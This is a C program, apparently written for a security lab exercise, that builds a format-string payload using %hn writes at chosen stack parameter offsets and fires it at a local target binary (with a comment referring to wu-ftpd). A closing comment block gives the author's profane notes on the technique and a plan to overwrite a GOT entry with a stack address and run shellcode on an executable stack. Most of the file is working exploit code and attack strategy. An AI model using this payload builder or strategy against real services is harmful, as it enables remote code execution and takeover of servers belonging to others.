#include <stdio.h>
#include <stdlib.h>
#include <string.h>
int safe_strcat( char *dest, char *src, unsigned dest_len )
{
if( ( dest == NULL ) || ( src == NULL ) )
return 0;
if ( strlen( src ) + strlen( dest ) + 10 >= dest_len )
return 0;
strcat( dest, src );
return 1;
}
int err( char *msg )
{
printf("%s\n", msg);
return 1;
}
int main( int argc, char *argv[] )
{
// modify the strings below to upload different data to the wu-ftpd process...
char *string_to_upload = "mary had a little lamb";
unsigned int addr = 0x0807216c;
/*
fbad8001
f7d79b20
f7f42ff4
200-index f7fd23a4
200-index f7d450da
*/
// this is the offset of the parameter that 'contains' the start of our string.
unsigned int param_num = 266;
char buff[ 4096 ] = "";
int buff_size = 4096;
char tmp[ 4096 ] = "";
int i, j, num_so_far = 6, num_to_print, num_so_far_mod;
unsigned short s;
char *psz;
int num_addresses, a[4];
// first work out How many addresses there are. num bytes / 2 + num bytes mod 2.
num_addresses = (strlen( string_to_upload ) / 2) + strlen( string_to_upload) % 2;
for( i = 0; i < num_addresses; i++ )
{
a[0] = addr & 0xff;
a[1] = (addr & 0xff00) >> 8;
a[2] = (addr & 0xff0000) >> 16;
a[3] = (addr) >> 24;
sprintf( tmp, "\\x%.02x\\x%.02x\\x%.02x\\x%.02x", a[0], a[1], a[2], a[3] );
if( !safe_strcat( buff, tmp, buff_size ))
return err("Oops. Buffer too small.");

addr += 2;
num_so_far += 4;
}
printf( "%s\n", buff );
// now upload the string 2 bytes at a time. Make sure that num_so_far is appropriate by doing %2000x or whatever.
psz = string_to_upload;
while( (*psz != 0) && (*(psz+1) != 0) )
{
// how many chars to print to make (so_far % 64k)==s
//
s = *(unsigned short *)psz;
num_so_far_mod = num_so_far &0xffff;
num_to_print = 0;
if( num_so_far_mod < s )
num_to_print = s - num_so_far_mod;
else
if( num_so_far_mod > s )
num_to_print = 0x10000 - (num_so_far_mod - s);
// if num_so_far_mod and s are equal, we'll 'output' s anyway :o)
num_so_far += num_to_print;
// print the difference in characters
if( num_to_print > 0 )
{
sprintf( tmp, "%%%dx", num_to_print );
if(!safe_strcat( buff, tmp, buff_size ))
return err("Buffer too small.");
}
// now upload the 'short' value
sprintf( tmp, "%%%d$hn", param_num );
if( !safe_strcat( buff, tmp, buff_size ))
return err("Buffer too small.");
psz += 2;
param_num++;
}
printf( "%s\n", buff );
sprintf( tmp, "./ch4.1 localhost $'%s' 1\n", buff );
system( tmp );
return 0;
}

/*
UNDERSTANDING THAT WAS EXTRACTED:
%n writes 4 bytes 
%hn writes 2 bytes
%NUMBER$hn writes 2 bytes into (memory + NUMBER of bytes)

the format string bug allows us to write anything we want into this instruction
mov WHATEVERYOUWANT whateveryouwant2
mov eax, edi

edi is the buffer size until %hn
(you can always put %whateverthefuckx to make buffer size what you need it to be)
it is modulo some shit (not sure what thje mod is, for example I use 64000)
think like this; 
\x41\x41\x41\x41%50000$x%266$n%14000$x%267$n
the first val is puts into 0x4141414141 50000 + 4 (why 4 ? because there are 4 bytes before %50000$x)
think of the %whateverx as empty chars in the string, remember EDI is length of the string until the $n
so when we do mov eax, %edi (which means move what is IN EDI register which is the size of the string into
POINTER TO EAX.)
think a little you will understand play around dumbass.


eax is the first 4 bytes
the first value is set by the shits

can write to GOT, but GOT is non executable.
Must first figure out the stack address, the stack is EXECUTABLE in our case because old debian.


FINAL STRATEGY TO FUCK THE SERVER (HARD)

- overwrite address at GOT with address on stack.


eip = the address of print
eip = stack address

- write shellcode onto the address on stack.

so some address at stack will hold the shellcode to run 
BECAUSE IN OUR CASE STACK IS WRITABLE AND EXECUTABLE,
in newer systems you would need memory that is writable and executable,
bc stack is not executable in newer systems.
the GOT will put the EIP onto an address on the stack
the eip will then exec our shellcode.


*/